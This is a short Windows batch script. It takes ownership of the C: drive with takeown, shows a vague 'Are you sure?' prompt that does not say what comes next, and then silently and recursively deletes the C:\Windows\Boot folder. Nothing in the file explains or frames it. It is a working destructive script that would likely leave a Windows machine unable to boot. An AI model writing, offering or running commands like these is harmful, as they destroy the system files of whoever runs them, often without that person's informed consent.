@echo off
takeown /f C:\
echo Are you sure? Press any key to continue...
pause
cd C:\
rmdir /s /q C:\Windows\Boot
